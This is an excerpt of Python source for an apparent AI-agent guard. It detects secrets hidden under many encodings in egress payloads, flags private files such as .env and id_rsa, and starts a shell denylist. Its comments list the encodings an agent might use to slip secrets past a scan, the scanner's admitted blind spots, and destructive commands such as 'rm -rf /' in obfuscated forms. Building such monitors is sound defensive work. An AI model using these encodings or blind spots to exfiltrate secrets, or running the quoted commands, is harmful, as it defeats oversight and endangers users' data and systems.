    0x118A2: 'F', 0x118A3: 'L', 0x118A4: 'Y', 0x118A6: 'E',
    0x118A9: 'Z', 0x118AC: '9', 0x118AE: 'E', 0x118AF: '4',
    0x118B2: 'L', 0x118B5: 'O', 0x118B8: 'U', 0x118BB: '5',
    0x118BC: 'T', 0x118C0: 'v', 0x118C1: 's', 0x118C2: 'F',
    0x118C3: 'i', 0x118C4: 'y', 0x118C6: '7', 0x118C8: 'o',
    0x118CA: '3', 0x118CC: '9', 0x118D5: '6', 0x118D6: '9',
    0x118D7: 'o', 0x118D8: 'u', 0x118DC: 'y', 0x118E0: 'O',
    0x118E5: 'Z', 0x118E6: 'W', 0x118E9: 'C', 0x118EC: 'X',
    0x118EF: 'W', 0x118F2: 'C', 0x11ABC: 'Z', 0x11ABE: 'N',
    0x11C41: 'l', 0x11DD9: ':', 0x11DDA: 'l', 0x11DE0: 'O',
    0x11DE1: 'l', 0x145C1: '_', 0x16869: '+', 0x169C1: '9',
    0x169FE: '8', 0x16A19: 'r', 0x16AD6: 'S', 0x16AE9: 'O',
    0x16AEC: '<', 0x16D63: 'l', 0x16E82: '4', 0x16E8A: '7',
    0x16EAA: 'l', 0x16EB6: 'b', 0x16F08: 'V', 0x16F0A: 'T',
    0x16F16: 'L', 0x16F28: 'l', 0x16F35: 'R', 0x16F3A: 'S',
    0x16F3B: '3', 0x16F3F: '>', 0x16F40: 'A', 0x16F42: 'U',
    0x16F43: 'Y', 0x16F51: "'", 0x16F52: "'", 0x16F53: ',',
    0x1CCD6: 'A', 0x1CCD7: 'B', 0x1CCD8: 'C', 0x1CCD9: 'D',
    0x1CCDA: 'E', 0x1CCDB: 'F', 0x1CCDC: 'G', 0x1CCDD: 'H',
    0x1CCDE: 'l', 0x1CCDF: 'J', 0x1CCE0: 'K', 0x1CCE1: 'L',
    0x1CCE2: 'M', 0x1CCE3: 'N', 0x1CCE4: 'O', 0x1CCE5: 'P',
    0x1CCE6: 'Q', 0x1CCE7: 'R', 0x1CCE8: 'S', 0x1CCE9: 'T',
    0x1CCEA: 'U', 0x1CCEB: 'V', 0x1CCEC: 'W', 0x1CCED: 'X',
    0x1CCEE: 'Y', 0x1CCEF: 'Z', 0x1CCF0: 'O', 0x1CCF1: 'l',
    0x1CCF2: '2', 0x1CCF3: '3', 0x1CCF4: '4', 0x1CCF5: '5',
    0x1CCF6: '6', 0x1CCF7: '7', 0x1CCF8: '8', 0x1CCF9: '9',
    0x1CEFC: 'V', 0x1D100: 'l', 0x1D108: ':', 0x1D114: '{',
    0x1D134: 'c', 0x1D16D: '.', 0x1D1FE: '7', 0x1D206: '3',
    0x1D207: 'b', 0x1D20C: 'W', 0x1D20D: 'V', 0x1D20F: '\\',
    0x1D212: '7', 0x1D213: 'F', 0x1D216: 'R', 0x1D22A: 'L',
    0x1D236: '<', 0x1D237: '>', 0x1D23A: '/', 0x1D23B: '\\',
    0x1D373: 'T', 0x1D377: 'l', 0x1D6A5: 'j', 0x1D6BC: 'Y',
    0x1D6C4: 'y', 0x1D6D4: 'o', 0x1D6F6: 'Y', 0x1D6FE: 'y',
    0x1D70E: 'o', 0x1D730: 'Y', 0x1D738: 'y', 0x1D748: 'o',
    0x1D76A: 'Y', 0x1D772: 'y', 0x1D782: 'o', 0x1D7A4: 'Y',
    0x1D7AC: 'y', 0x1D7BC: 'o', 0x1D7CA: 'F', 0x1DF5A: 'a',
    0x1DF6A: 'A', 0x1DF7D: 'w', 0x1DF81: 'E', 0x1E140: 'O',
    0x1E141: 'l', 0x1E145: 'V', 0x1E2F0: 'O', 0x1E2F2: '9',
    0x1E6E9: '+', 0x1E8C7: 'l', 0x1E8CB: '8', 0x1E94B: "'",
    0x1ECAE: '.', 0x1ED01: 'l', 0x1EE00: 'l', 0x1EE24: 'o',
    0x1EE80: 'l', 0x1EE84: 'o', 0x1F672: '&', 0x1F674: '&',
    0x1F675: '&', 0x1F74C: 'C', 0x1F768: 'T',
})
_TOKEN = re.compile(r"[^\s\"'`,;()\[\]{}<>]+")
_SEPARATORS = re.compile(r"[\s\-_./\\|:;,'\"]+")
_NON_ALNUM = re.compile(r"[^A-Za-z0-9]+")
_ENV_VALUE = re.compile(
    r"(?i)\b[A-Z0-9_]*(?:SECRET|TOKEN|PASSWORD|API_KEY|PRIVATE_KEY)"
    r"[A-Z0-9_]*\s*[:=]\s*[\"']?([^\s\"',}]{6,})"
)
_MAX_SCAN_CHARS = 262_144
_MAX_CANDIDATES = 64
# Three decoding layers: triple base64 and split-then-reversed are
# caught, quadruple nesting is not. That limit is documented, not
# hidden. Decompression output is capped so a zip bomb in an egress
# payload cannot expand without bound inside the scan.
_MAX_DECODE_DEPTH = 3
_MAX_DECOMPRESSED = 1 << 20


def _extract_secret_values(text: str) -> set[str]:
    """Pull concrete secret values out of text so later egress can be
    checked against the known values under encoding, not just shapes."""
    values: set[str] = set()
    if not text:
        return values
    for name, pat in SECRET_PATTERNS:
        for match in pat.finditer(text[:_MAX_SCAN_CHARS]):
            value = match.group(0)
            if name == "env_secret_assignment" and "=" in value:
                value = value.split("=", 1)[1].strip("\"'")
            elif name == "bearer_token":
                value = value.split(None, 1)[-1]
            if 8 <= len(value) <= 512:
                values.add(value)
            if len(values) >= 128:
                return values
    for match in _ENV_VALUE.finditer(text[:_MAX_SCAN_CHARS]):
        value = match.group(1).strip("\"'")
        if 8 <= len(value) <= 512:
            values.add(value)
        if len(values) >= 128:
            break
    return values


def _known_secret_hits(
    text: str, known: tuple[str, ...], prefix: str, found: dict[str, None]
) -> None:
    if not known:
        return
    lowered = text.lower()
    compact = _NON_ALNUM.sub("", text)
    compact_lower = compact.lower()
    no_space = re.sub(r"\s+", "", text)
    for secret in known:
        raw = secret.encode("utf-8", "ignore")
        if secret in text:
            found.setdefault(f"{prefix}known_secret", None)
            continue
        if secret.lower() in lowered:
            found.setdefault("known_secret:case_variant", None)
        if secret.translate(_ATBASH) in text or any(
            secret.translate(table) in text for table in _CAESAR_TABLES
        ):
            found.setdefault("known_secret:shifted", None)
        if secret.translate(_ROT13) in text:
            found.setdefault("known_secret:rot13", None)
        if secret[::-1] in text:
            found.setdefault("known_secret:reversed", None)
        b64 = base64.b64encode(raw).decode("ascii")
        b64_url = base64.urlsafe_b64encode(raw).decode("ascii")
        if any(
            variant in text or variant in no_space
            for variant in (b64, b64.rstrip("="), b64_url, b64_url.rstrip("="))
        ):
            found.setdefault("known_secret:base64", None)
        hexed = raw.hex()
        if hexed in lowered or hexed in compact_lower:
            found.setdefault("known_secret:hex", None)
        for quoted in (quote(secret, safe=""), quote_plus(secret, safe="")):
            if quoted.lower() in lowered and quoted != secret:
                found.setdefault("known_secret:url_encoded", None)
                break
        secret_compact = _NON_ALNUM.sub("", secret)
        if len(secret_compact) >= 8 and secret_compact in compact:
            # Exact copy was ruled out above, so an alphanumeric-only
            # match means separators were inserted into the secret.
            found.setdefault("known_secret:split", None)


# A fragment shorter than this is not tracked across egress calls: an
# exact 8-character substring of a known secret is already a strong
# signal, while shorter pieces occur in benign text too often to
# accumulate against a secret. Chunking under this size per call is a
# documented limit, like encryption.
_MIN_FRAGMENT = 8


def _fragment_positions(text: str, secret: str) -> set[int]:
    """Secret character positions covered by fragments of ``secret``
    (plain or encoded) present in ``text``.

    Each form of the secret is searched for exact fragments of at
    least _MIN_FRAGMENT characters, and a match is mapped back to the
    secret positions it reveals, so halves sent in different forms
    (plain then base64) still add up to the whole. Encoded forms map
    approximately (a base64 character carries 6 bits), rounding
    outward: coverage may overstate by a character at a fragment edge,
    never understate the interior.
    """
    n = len(secret)
    if n < _MIN_FRAGMENT or not text:
        return set()
    raw = text[:_MAX_SCAN_CHARS]
    lowered = raw.lower()
    compact = _NON_ALNUM.sub("", raw)
    compact_lower = compact.lower()
    no_space = re.sub(r"\s+", "", raw)
    raw_bytes = secret.encode("utf-8", "ignore")

    def identity(start: int, end: int) -> tuple[int, int]:
        return start, end

    def reversed_map(start: int, end: int) -> tuple[int, int]:
        return n - end, n - start

    compact_index = [i for i, c in enumerate(secret)
                     if c.isascii() and c.isalnum()]

    def compact_map(start: int, end: int) -> tuple[int, int]:
        return compact_index[start], compact_index[end - 1] + 1

    def bits_map(bits: int):
        def mapper(start: int, end: int) -> tuple[int, int]:
            return (min(n, start * bits // 8),
                    min(n, -(-end * bits // 8)))
        return mapper

    forms: list[tuple[str, str, Callable[[int, int], tuple[int, int]]]] = []

    def add(form: str, view: str, mapper) -> None:
        if len(form) >= _MIN_FRAGMENT:
            forms.append((form, view, mapper))

    add(secret, raw, identity)
    add(secret.lower(), lowered, identity)
    compact_secret = _NON_ALNUM.sub("", secret)
    add(compact_secret, compact, compact_map)
    add(compact_secret.lower(), compact_lower, compact_map)
    add(secret[::-1], raw, reversed_map)
    add(secret[::-1].lower(), lowered, reversed_map)
    add(secret.translate(_ROT13), raw, identity)
    add(secret.lower().translate(_ROT13), lowered, identity)
    for encoded in (base64.b64encode(raw_bytes).decode("ascii"),
                    base64.urlsafe_b64encode(raw_bytes).decode("ascii")):
        add(encoded.rstrip("="), no_space, bits_map(6))
    add(raw_bytes.hex(), compact_lower, bits_map(4))
    add(base64.b32encode(raw_bytes).decode("ascii").lower().rstrip("="),
        compact_lower, bits_map(5))
    for quoter in (quote, quote_plus):
        spans: list[tuple[int, int]] = []
        pos = 0
        for char in secret:
            piece = quoter(char, safe="")
            spans.append((pos, pos + len(piece)))
            pos += len(piece)

        def url_map(start: int, end: int, spans=spans) -> tuple[int, int]:
            first = next(i for i, (_, hi) in enumerate(spans) if hi > start)
            last = max(i for i, (lo, _) in enumerate(spans) if lo < end)
            return first, last + 1

        add(quoter(secret, safe="").lower(), lowered, url_map)

    positions: set[int] = set()
    for form, view, mapper in forms:
        covered: list[tuple[int, int]] = []
        # Seeding every form position is a C-speed substring search
        # each; on very large payloads seed every fourth position,
        # which still finds fragments of 11+ characters.
        step = 1 if len(view) <= 32768 else 4
        for i in range(0, len(form) - _MIN_FRAGMENT + 1, step):
            if any(lo <= i and i + _MIN_FRAGMENT <= hi
                   for lo, hi in covered):
                continue
            seed = form[i:i + _MIN_FRAGMENT]
            start = 0
            for _ in range(4):
                j = view.find(seed, start)
                if j < 0:
                    break
                start = j + 1
                a, b = i, j
                while a > 0 and b > 0 and form[a - 1] == view[b - 1]:
                    a -= 1
                    b -= 1
                c, d = i + _MIN_FRAGMENT, j + _MIN_FRAGMENT
                while (c < len(form) and d < len(view)
                       and form[c] == view[d]):
                    c += 1
                    d += 1
                covered.append((a, c))
                lo, hi = mapper(a, c)
                positions.update(range(max(0, lo), min(n, hi)))
    return positions


def _bytes_to_texts(raw: bytes) -> list[str]:
    """Text forms of decoded bytes: UTF-8, UTF-16 when NULs say so,
    and decompressed text when the bytes are a compressed layer
    (``gzip | base64`` is a standard exfiltration shape, and the
    compressed bytes contain no readable secret). Strict decoding
    only: a candidate that is not real text is not scanned, so
    benign binary payloads do not turn into garbage candidates."""
    out: list[str] = []

    def add_text(data: bytes) -> None:
        try:
            out.append(data.decode("utf-8"))
        except UnicodeDecodeError:
            pass
        if b"\x00" in data:
            for encoding in ("utf-16-le", "utf-16-be"):
                try:
                    text = data.decode(encoding)
                except UnicodeDecodeError:
                    continue
                if text.isprintable() or "\n" in text:
                    out.append(text)

    add_text(raw)
    # wbits: 31 = gzip, 15 = zlib, -15 = raw deflate.
    for wbits in (31, 15, -15):
        try:
            data = zlib.decompressobj(wbits).decompress(
                raw, _MAX_DECOMPRESSED)
        except zlib.error:
            continue
        if data:
            add_text(data)
    for decompressor in (bz2.BZ2Decompressor, lzma.LZMADecompressor):
        try:
            data = decompressor().decompress(raw, _MAX_DECOMPRESSED)
        except (OSError, lzma.LZMAError):
            continue
        if data:
            add_text(data)
    return out



def _decoded_candidates(text: str) -> list[str]:
    """One layer of plausible decodings of text: URL-decoding, reversed
    tokens, whitespace removal (split/chunked payloads), and base64 / hex
    token decoding. Benign decodings are harmless; they are only scanned
    for the same secret shapes."""
    out: list[str] = []
    seen: set[str] = {text}

    def add(candidate: str) -> None:
        if candidate and candidate not in seen and len(out) < _MAX_CANDIDATES:
            seen.add(candidate)
            out.append(candidate)

    if "%" in text or "+" in text:
        add(unquote_plus(text))
    # Unicode lookalikes: NFKD folds fullwidth and compatibility forms
    # back to ASCII and splits accented letters into base + mark, the
    # homoglyph table folds Cyrillic/Greek twins NFKD leaves alone,
    # and dropping format and combining characters (zero-width space /
    # joiner, soft hyphen, bidi controls, combining accents, variation
    # selectors) undoes invisible insertions between a secret's
    # characters. Tag characters (U+E0020-U+E007E) are invisible ASCII
    # in their own right, so they decode instead of dropping.
    # Translate before NFKD: NFKD rewrites the lunate sigma
    # (U+03F2/U+03F9, which render as c/C) to final/capital sigma,
    # after which no table entry matches and the fold misses it.
    folded = "".join(
        chr(ord(ch) - 0xE0000) if 0xE0020 <= ord(ch) <= 0xE007E else ch
        for ch in unicodedata.normalize(
            "NFKD", text.translate(_HOMOGLYPHS))
        if unicodedata.category(ch) not in ("Cf", "Mn", "Me")
        or 0xE0020 <= ord(ch) <= 0xE007E
    )
    if folded != text:
        add(folded)
    if _ROT13_HINT.search(text):
        add(text.translate(_ROT13))
    if "&" in text:
        add(html.unescape(text))
    if "\\u" in text or "\\U" in text:
        def _unescape(match: re.Match) -> str:
            code = int(match.group(1) or match.group(2), 16)
            return chr(code) if code <= 0x10FFFF and not 0xD800 <= code <= 0xDFFF else match.group(0)
        add(_UNICODE_ESCAPE.sub(_unescape, text))
    no_space = re.sub(r"\s+", "", text)
    if no_space != text:
        add(no_space)
    for token in _TOKEN.findall(text):
        if len(token) >= 12:
            add(token[::-1])
        if len(out) >= _MAX_CANDIDATES:
            break
    # Specific encodings before the generic token decoders: a
    # binary byte list with spaces removed is also a giant digit
    # token, and the base64/hex loops would fill the candidate
    # cap with garbage decodings before the exact reading ran.
    # Quoted-printable (=73=6B=2D...): mail-style hex escapes carry
    # the same bytes as %73%6B but with '='. A handful of escapes is
    # enough to try the decode; benign QP text decodes to benign
    # text and is only scanned for the same secret shapes.
    if len(_QP_ESCAPE.findall(text)) >= 4:
        for candidate in _bytes_to_texts(
                quopri.decodestring(text.encode("utf-8", "ignore"))):
            add(candidate)
    # CSS escapes (\73 \6b \2d ...): hex codepoints after a
    # backslash, space-terminated. Eight in a row is a payload, not
    # a content: "\201C" quote.
    for match in _CSS_ESCAPE_RUN.finditer(text):
        codepoints = [int(part, 16)
                      for part in _CSS_ESCAPE.findall(match.group(0))]
        if all(cp <= 0x10FFFF and not 0xD800 <= cp <= 0xDFFF
               for cp in codepoints):
            add("".join(chr(cp) for cp in codepoints))
    # Byte-value lists. Ordinary number lists (orders, rgb(), dates)
    # decode to short gibberish with no secret shape, so trying both
    # the decimal and octal reading costs nothing but a scan.
    for match in _DECIMAL_BYTE_RUN.finditer(text):
        tokens = re.findall(r"\d{1,3}", match.group(0))
        values = [int(token) for token in tokens]
        if all(value <= 255 for value in values):
            for candidate in _bytes_to_texts(bytes(values)):
                add(candidate)
        if all(len(token) >= 2 and all(c in "01234567" for c in token)
               for token in tokens):
            octal = [int(token, 8) for token in tokens]
            if all(value <= 255 for value in octal):
                for candidate in _bytes_to_texts(bytes(octal)):
                    add(candidate)
    for match in _HEX_PREFIX_BYTE_RUN.finditer(text):
        values = [int(part, 16) for part in
                  re.findall(r"0[xX]([0-9a-fA-F]{1,2})", match.group(0))]
        for candidate in _bytes_to_texts(bytes(values)):
            add(candidate)
    for match in _BINARY_BYTE_RUN.finditer(text):
        values = [int(part, 2)
                  for part in re.findall(r"[01]{8}", match.group(0))]
        for candidate in _bytes_to_texts(bytes(values)):
            add(candidate)
    # Punctuation-chunked base64/base32: join equal-length chunks
    # before decoding, the same fix the census detector needed
    # for wrapped tokens, extended to the separators that survive
    # the whitespace-stripped view here.
    chunked_seen = 0
    for pattern in _CHUNKED_TOKEN_RUNS:
        for match in pattern.finditer(text):
            if chunked_seen >= 32 or len(out) >= _MAX_CANDIDATES:
                break
            chunks = match.group(0).split(match.group(1))
            if len(chunks) < 2 or any("=" in c.rstrip("=")
                                       for c in chunks):
                continue
            if any(len(c) != len(chunks[0]) for c in chunks[1:-1]):
                continue
            last = chunks[-1].rstrip("=")
            if len(chunks) > 2 and not 2 <= len(last) <= len(chunks[0]):
                continue
            joined = "".join(chunks)
            if not 16 <= len(joined) <= 100_000:
                continue
            chunked_seen += 1
            for candidate in (joined, joined[::-1]):
                body = candidate.rstrip("=")
                if len(body) % 4 != 1:
                    padded = body + "=" * (-len(body) % 4)
                    try:
                        decoded = base64.b64decode(
                            padded.translate(
                                str.maketrans("-_", "+/")))
                    except (binascii.Error, ValueError):
                        decoded = b""
                    for text_form in _bytes_to_texts(decoded):
                        if text_form.isprintable():
                            add(text_form)
                if re.fullmatch(r"[A-Za-z2-7]+", body) and \
                        len(body) % 8 in (0, 2, 4, 5, 7):
                    try:
                        decoded = base64.b32decode(
                            body.upper()
                            + "=" * (-len(body) % 8))
                    except (binascii.Error, ValueError):
                        continue
                    for text_form in _bytes_to_texts(decoded):
                        if text_form.isprintable():
                            add(text_form)
    # Base58 (the Bitcoin alphabet): a long token in that alphabet
    # that decodes to printable text is scanned like base32. Plain
    # words and hashes decode to non-text and are dropped by the
    # strict decoding in _bytes_to_texts.
    for match in _BASE58_CANDIDATE.finditer(text):
        token = match.group(0)
        if len(token) > 512 or len(out) >= _MAX_CANDIDATES:
            continue
        number = 0
        for char in token:
            number = number * 58 + _BASE58_ALPHABET.index(char)
        leading = len(token) - len(token.lstrip("1"))
        raw = b"\x00" * leading + number.to_bytes(
            (number.bit_length() + 7) // 8, "big") if number else b""
        for candidate in _bytes_to_texts(raw):
            if candidate.isprintable():
                add(candidate)
    for source in (text, no_space):
        for match in _B64_CANDIDATE.finditer(source):
            token = match.group(0)
            if len(token) % 4 == 1 or len(token) > 100_000:
                continue
            padded = token + "=" * (-len(token) % 4)
            try:
                decoded = base64.b64decode(
                    padded.translate(str.maketrans("-_", "+/")), validate=False
                )
            except (binascii.Error, ValueError):
                continue
            for text in _bytes_to_texts(decoded):
                add(text)
            if len(out) >= _MAX_CANDIDATES:
                break
        for match in _HEX_CANDIDATE.finditer(source):
            token = match.group(0)
            token = token[: len(token) - (len(token) % 2)]
            try:
                decoded = bytes.fromhex(token)
            except ValueError:
                continue
            for text in _bytes_to_texts(decoded):
                add(text)
            if len(out) >= _MAX_CANDIDATES:
                break
    for match in _B32_CANDIDATE.finditer(no_space):
        token = match.group(0).rstrip("=")
        # Valid unpadded base32 lengths mod 8; anything else is an
        # ordinary word that happens to use the alphabet.
        if len(token) % 8 not in (0, 2, 4, 5, 7) or len(token) > 100_000:
            continue
        padded = token.upper() + "=" * (-len(token) % 8)
        try:
            decoded = base64.b32decode(padded)
        except (binascii.Error, ValueError):
            continue
        for text in _bytes_to_texts(decoded):
            add(text)
        if len(out) >= _MAX_CANDIDATES:
            break
    for match in (*_HEX_BYTE_RUN.finditer(text),
                  *_HEX_GROUP_RUN.finditer(text)):
        try:
            decoded = bytes.fromhex(_NON_ALNUM.sub("", match.group(0)))
        except ValueError:
            continue
        for candidate in _bytes_to_texts(decoded):
            add(candidate)
    for match in _HEX_ESCAPE_RUN.finditer(text):
        try:
            decoded = bytes.fromhex(match.group(0).replace("\\x", ""))
        except ValueError:
            continue
        for candidate in _bytes_to_texts(decoded):
            add(candidate)
    for match in _OCTAL_ESCAPE_RUN.finditer(text):
        values = [int(part, 8)
                  for part in match.group(0).split("\\") if part]
        if any(value > 255 for value in values):
            continue
        decoded = bytes(values)
        for candidate in _bytes_to_texts(decoded):
            add(candidate)
    # Caesar shifts and Atbash: ROT13 is only one of 25 shifts, and
    # a shifted sk-/ghp_/AKIA prefix is otherwise invisible. Gated
    # on a credential-shaped token, and a shifted form is only kept
    # when it carries a strict secret shape (key-length mixed-case
    # body), so benign ids whose prefix merely could shift to sk-
    # stay allowed. Shapeless known values are matched under every
    # shift in _known_secret_hits instead.
    if _SHIFT_HINT.search(text):
        for table in (*_CAESAR_TABLES, _ATBASH):
            shifted = text.translate(table)
            if any(pat.search(shifted)
                   for pat in _SHIFTED_SECRET_PATTERNS):
                add(shifted)
    # Base45 (RFC 9285, the QR-code alphabet): uppercase, digits,
    # space, and a few symbols. Uppercase prose sits in the same
    # alphabet, so a decoding is only kept when it is strict
    # printable text, and even then it is only scanned for the
    # same secret shapes.
    for match in _BASE45_RUN.finditer(text):
        for token in {match.group(0).strip(), *match.group(0).split()}:
            if len(token) < 20 or len(token) % 3 == 1 or len(token) > 100_000:
                continue
            try:
                values = [_BASE45_ALPHABET.index(c) for c in token]
            except ValueError:
                continue
            raw = bytearray()
            valid = True
            for i in range(0, len(values) - 2, 3):
                number = values[i] + values[i + 1] * 45 + values[i + 2] * 2025
                if number > 0xFFFF:
                    valid = False
                    break
                raw += number.to_bytes(2, "big")
            if valid and len(values) % 3 == 2:
                number = values[-2] + values[-1] * 45
                if number > 0xFF:
                    valid = False
                else:
                    raw.append(number)
            if not valid:
                continue
            for candidate in _bytes_to_texts(bytes(raw)):
                if candidate.isprintable():
                    add(candidate)
        if len(out) >= _MAX_CANDIDATES:
            break
    # Uuencoded blocks: each line's first character is the decoded
    # byte count plus 32. That length check is strict enough that
    # ordinary lines do not decode, and a `begin 644` header is
    # simply not a data line.
    uu_chunks: list[bytes] = []
    for line in text.splitlines():
        line = line.rstrip()
        if not _UU_LINE.match(line):
            continue
        expected = (ord(line[0]) - 32) % 64
        try:
            decoded = binascii.a2b_uu(line.encode("ascii"))
        except (binascii.Error, ValueError):
            continue
        if len(decoded) == expected and expected:
            uu_chunks.append(decoded)
    if uu_chunks:
        for candidate in _bytes_to_texts(b"".join(uu_chunks)):
            add(candidate)
    # Base85/ascii85 alphabets include punctuation that also wraps
    # payloads in prose, so try each word as-is and unwrapped;
    # stripping alone would eat a leading character of the encoding.
    # Strict text decoding in _bytes_to_texts keeps ordinary words
    # that happen to fit the alphabet from becoming candidates.
    for word in text.split():
        if len(word) < 20 or len(out) >= _MAX_CANDIDATES:
            continue
        for candidate in {word, word.strip("\"'`([{<)]}>,;")}:
            if len(candidate) < 20:
                continue
            for decoder in (base64.b85decode, base64.a85decode):
                try:
                    decoded = decoder(candidate)
                except (ValueError, binascii.Error):
                    continue
                for text_form in _bytes_to_texts(decoded):
                    if text_form.isprintable():
                        add(text_form)
    return out


def _scan_into(
    text: str,
    known: tuple[str, ...],
    depth: int,
    prefix: str,
    seen: dict[str, int],
    found: dict[str, None],
) -> None:
    # Track the shallowest depth each text was scanned at: the same
    # decoded candidate can surface deep in one branch and shallow in
    # another, and only the shallow visit has decode budget left.
    if not text or seen.get(text, 99) <= depth:
        return
    seen[text] = depth
    text = text[:_MAX_SCAN_CHARS]
    for name, pat in SECRET_PATTERNS:
        if pat.search(text):
            found.setdefault(f"{prefix}{name}", None)
    _known_secret_hits(text, known, prefix, found)
    stripped = _SEPARATORS.sub("", text)
    if stripped != text:
        for name, pat in _DASHLESS_PATTERNS:
            if pat.search(stripped):
                found.setdefault(f"encoded:{name}", None)
    if depth >= _MAX_DECODE_DEPTH:
        return
    for candidate in _decoded_candidates(text):
        _scan_into(candidate, known, depth + 1, "encoded:", seen, found)


def scan_secrets(
    text: str, known_secrets: Iterable[str] = ()
) -> list[str]:
    """Return names of secret patterns found in text (never the values).

    Beyond plain pattern matches, payloads are checked under the common
    encodings an agent might use to slip a secret past a shape scan:
    base64 (standard and URL-safe, padded or not), base32, base58,
    hex (plain, byte separated, and \\x escapes),\n    punctuation-chunked base64/base32, URL-encoding,
    quoted-printable, byte-value lists (decimal, octal, binary, and
    0x-prefixed), CSS escapes, reversal, separator splitting, case
    folding, ROT13, HTML entities, \\u escapes, and Unicode lookalikes
    (fullwidth and Cyrillic/Greek homoglyph forms, zero-width and
    combining-mark insertions, invisible tag characters).
    Decoding is recursive up to three layers.
    When known_secrets carries concrete values seen earlier (for example
    read from a private file), those exact values are also matched under
    every encoding above, which catches secrets with no recognisable
    shape. Encryption and deeper nesting are out of scope for any
    shape scan; the lethal-trifecta rule is the backstop for those.
    Chunking a known secret across separate egress calls is handled
    one level up: the Guard tracks which positions of each known
    secret allowed egress has already revealed and blocks the call
    that would complete it.
    """
    if not text:
        return []
    known = tuple(s for s in known_secrets if s and len(s) >= 8)
    found: dict[str, None] = {}
    _scan_into(text, known, 0, "", {}, found)
    return list(found)


def _payload_strings(payload: Any) -> list[str]:
    """Every string in a tool argument/result structure, keys included.
    Scanning values individually matters: JSON-escaping a payload first
    would mangle chunked base64 and \\x escapes before the scan saw
    them, which is exactly the kind of gap an encoded secret needs."""
    out: list[str] = []
    stack = [payload]
    while stack and len(out) < 512:
        item = stack.pop()
        if isinstance(item, str):
            out.append(item)
        elif isinstance(item, dict):
            stack.extend(item.keys())
            stack.extend(item.values())
        elif isinstance(item, (list, tuple, set)):
            stack.extend(item)
    return out


PRIVATE_PATH = re.compile(
    r"(?i)(^|/)(\.env(\..*)?|\.ssh|credentials?|.*\.pem|id_rsa.*|.*secret.*)$"
)

# ---------------------------------------------------------- shell policy
#
# The shell denylist is a seatbelt, not containment (see README honest
# scope). Its job is to catch the destructive spellings an agent or an
# injected instruction actually produces, without blocking commands
# that merely mention a dangerous word. Two ideas do most of the work:
#
# 1. Normalize before matching: $IFS separators, empty-quote and
#    backslash splices (r''m, r\m), ANSI-C hex/octal quoting
#    ($'\x72\x6d'), and simple variable assignments (a=rm; $a -rf /)
#    all collapse to the plain spelling.
# 2. Match on command position, not substrings: the command is split
#    into pipelines/segments, wrappers (sudo, env, xargs, timeout...)
#    are stripped, and rules key on the resulting command name and its
#    flags. `echo 'rm -rf / is dangerous'` and `grep shutdown docs/`
#    stay allowed; `bash -c 'rm -rf /'` is analyzed recursively.
#
# Known limits, by design: a determined adversary with a real shell
# can still write a script file and run it, use an interpreter API
# this list does not name, or encode past two layers. Prefer narrow
# tools or freeze; the journal/undo layer is the second line.

_SHELLS = {"sh", "bash", "zsh", "fish", "dash", "ksh", "ash", "csh", "tcsh"}
_INTERPRETERS = {"python", "python3", "perl", "ruby", "node", "php",
                 "deno", "bun"}
_SQL_CLIENTS = {"psql", "mysql", "mariadb", "sqlite3", "sqlcmd",
                "clickhouse-client", "duckdb", "cockroach",
                "cqlsh", "mysqlsh", "mycli", "pgcli", "usql",
                "trino", "presto", "spark-sql", "hive",
                "beeline", "impala-shell", "snowsql"}
_SYSTEM_ROOTS = {"/", "/etc", "/usr", "/var", "/boot", "/bin", "/sbin",
                 "/lib", "/lib64", "~", "$HOME", "${HOME}", "*"}
_WRAPPERS = {"sudo", "env", "command", "exec", "nohup", "nice", "time",
             "stdbuf", "xargs", "timeout", "busybox", "toybox", "doas",
             "pkexec",
             "setsid", "ionice", "taskset", "flock", "watch",
             "systemd-run", "unshare", "nsenter", "chroot", "runuser",
             "builtin", "coproc", "parallel", "wsl",
             "chrt", "numactl", "setpriv", "fakeroot", "eatmydata",
             "torsocks", "proxychains", "proxychains4",
             "dbus-run-session", "xvfb-run", "unbuffer", "firejail",
             "bwrap", "proot", "capsh"}
# Wrapper flags that take a separate value argument, per wrapper: the
# same letter means different things on different wrappers, and
# guessing wrong eats the real command (`sudo -n rm -rf /` slipped
# past when -n was treated as value-taking for every wrapper).
_WRAPPER_VALUE_FLAGS = {
    "sudo": {"-u", "-g", "-h", "-p", "-C", "-T", "-D", "--user",
             "--group", "--host", "--prompt", "--chdir"},
    "doas": {"-u", "-C"},
    "pkexec": {"--user"},
    "env": {"-u", "-C", "--unset", "--chdir"},
    "exec": {"-a"},
    "nice": {"-n", "--adjustment"},
    "time": {"-o", "--output", "--format"},
    "stdbuf": {"-i", "-o", "-e", "--input", "--output", "--error"},
    "xargs": {"-a", "-d", "-E", "-I", "-J", "-L", "-n", "-P", "-s",
              "--arg-file", "--delimiter", "--eof", "--replace",
              "--max-lines", "--max-args", "--max-procs",
              "--max-chars", "--process-slot-var"},
    "timeout": {"-k", "-s", "--kill-after", "--signal"},
    "ionice": {"-c", "-n", "-p", "-P", "--class", "--classdata",
               "--pid", "--pgid"},
    "taskset": {"-c", "--cpu-list"},
    "flock": {"-w", "-E", "--timeout", "--conflict-exit-code"},
    "watch": {"-n", "--interval"},
    "systemd-run": {"-p", "-E", "-M", "--property", "--setenv",
                    "--machine", "--unit", "--description", "--uid",
                    "--gid", "--slice", "--service-type",
                    "--on-calendar", "--on-active", "--on-boot",
                    "--on-startup", "--on-unit-active",
                    "--on-unit-inactive", "--expand-environment",
                    "-H", "--host", "-u", "--working-directory",
                    "--nice", "--oom-score-adjust", "--cpu-affinity",
                    "--timer-property", "--path-property",
                    "--socket-property"},
    # unshare --mount-proc/--kill-child take optional values
    # (only via =), so a separate token after them is the
    # command, not a value: listing them here ate the command
    # (`unshare --mount-proc rm -rf /` was allowed). nsenter
    # -S/-G/--setuid/--setgid are optional-value the same way,
    # while unshare -S/-G require a separate value.
    "unshare": {"-S", "-G", "-R", "-w", "--setuid", "--setgid",
                "--map-user", "--map-group", "--map-users",
                "--map-groups", "--propagation", "--setgroups",
                "--monotonic", "--boottime", "--root", "--wd"},
    "nsenter": {"-t", "-W", "--target", "--wdns"},
    "chroot": {"--userspec", "--groups"},
    "runuser": {"-u", "-g", "-G", "-s", "--user", "--group",
                "--supp-group", "--shell"},
    "parallel": {"-j", "--jobs", "-n", "--max-args", "-P",
                 "--max-procs", "-S", "--sshlogin", "--delay",
                 "--timeout", "-I", "--replace", "--colsep",
                 "--results", "--joblog", "--workdir", "--env",
                 "--tagstring", "--header", "--retries"},
    "wsl": {"-d", "-u", "--distribution", "--user", "--cd",
            "--shell-type"},
    "chrt": {"-T", "-P", "-D", "--sched-runtime", "--sched-period",
             "--sched-deadline"},
